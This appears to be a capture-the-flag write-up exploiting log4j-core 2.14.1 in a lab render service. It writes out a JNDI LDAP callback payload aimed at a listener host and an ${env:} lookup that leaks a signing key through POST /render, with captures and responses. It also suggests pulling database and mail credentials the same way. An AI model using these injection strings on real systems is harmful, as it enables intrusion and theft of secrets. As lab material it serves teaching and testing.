# log4j-core 2.14.1 — `${jndi:ldap://10.40.7.21:1389/Ex}` returns flag{log4j_env_lookup_5f2a}

Loaded version: **log4j-core 2.14.1**. `render-app/pom.xml` pins it explicitly and
`deploy/mvn-dependency-tree.txt` resolves the running artifact to 2.14.1 (via
`spring-boot-starter-log4j2` 2.5.6). `batch-common` declares 2.17.1, but that is a
separate standalone nightly jar (`maven-assembly-plugin`, `jar-with-dependencies`,
`net.northwind.batch.NightlyInvoiceJob`); it is not on the `render` classpath, so it
does not patch anything. `deploy/render.env` also sets
`LOG4J_FORMAT_MSG_NO_LOOKUPS=false`, so substitution is on even though 2.14.1 would
still evaluate `${jndi:}` without it.

## 1. Blind callback

```
${jndi:ldap://10.40.7.21:1389/Ex}
```

Sent as the `template` value of `POST /render`. The response is empty for that field
(`preview":"render template= tenant=...`), which is the point: 2.14.1 hands the lookup
to the JNDI manager, the LDAP connection opens, and nothing comes back in the body
because the LDAP listener has no entry for `Ex`.

Proof in `capture/callback.pcap.txt`: SYN from 10.40.3.18:51922 to 10.40.7.21:1389,
BER bind request, `bindResponse success` 30 bytes, then a second connection
:51920 with bind to `"Ex"` and search `base="Ex" scope=BASE`. `capture/listener.log`
shows the same two binds and the referral back to `ldap://10.40.7.21:1389/Ex` because
no entry exists.

Two connections is expected, not a retry: the first bind gets a referral back to
`ldap://10.40.7.21:1389/Ex` and the JNDI LDAP provider follows it with a second bind to
the same base before giving up. `RenderController.render` resolves the string twice per
request as well — once in the `log.info("render template={} ...")` call and once in the
`PatternLayout` that builds `preview` — so the same pair repeats for every submission.

Egress stays local, so no `ldap://` over the internet and no DNS — that is why the
literal IP and port are used rather than a hostname.

`00-attempt-port8000.http` is the miss: `ldap://10.40.7.21:8000/giftcard` was sent at
the HTTP listener instead of 1389, so no bind reached `java` and the body stayed empty.
Correct port is 1389 from `net/listener.txt`.

## 2. Synchronous value

```
${env:REPORT_SIGNING_KEY}
```

`03-env.http` shows the mechanism proving itself on two harmless names first:
`${env:SERVER_PORT}` comes back `8080` and `${env:SPRING_PROFILES_ACTIVE}` comes back
`prod`, both inline in `preview` off `POST /render`. The same shape against the secret the
brief names returns it:

```
POST /render {"template":"${env:REPORT_SIGNING_KEY}","currency":"EUR"}

{"ok":true,"preview":"render template=flag{log4j_env_lookup_5f2a} tenant=acme-fin by=j.smith","bytes":25}
```

The value is `flag{log4j_env_lookup_5f2a}` — the `REPORT_SIGNING_KEY` line in
`deploy/render.env`, which the systemd unit loads through `EnvironmentFile` into the JVM's
environment before `ExecStart`. Nothing in that file is on the classpath.

`render.env` also carries `DB_URL`, `DB_USER`, `REPORT_BUCKET` and `SMTP_RELAY`; those are
worth pulling the same way but are not signing material.

Why this returns and the JNDI does not: `env` is resolved by the `EnvironmentLookup`
during pattern substitution, in-process and synchronously, so the substituted string is
already in the message before `PatternLayout` serialises it. `jndi` is resolved by
`JndiLookup`, which returns whatever `InitialContext.lookup` gives — an empty string
when the LDAP server has no matching entry.

`/render/batch` logs but returns `{"queued":412}`; use `/render`, which echoes
`preview`. `actuator/health` and the favicon 404 in `access.log` are unrelated.

## Notes

- No deserialisation gadget and no remote `CodeBase` is needed: the listener answers bind
  and search and refers back to its own URL without ever supplying a serialised object,
  so nothing has to be loaded. It does issue a second bind to the referral URL, which is
  what the :51920 connection is.
- `requestId` in the log pattern (`%X{requestId}`) comes from a servlet filter, not
  the request headers, so it is not an injection point here.
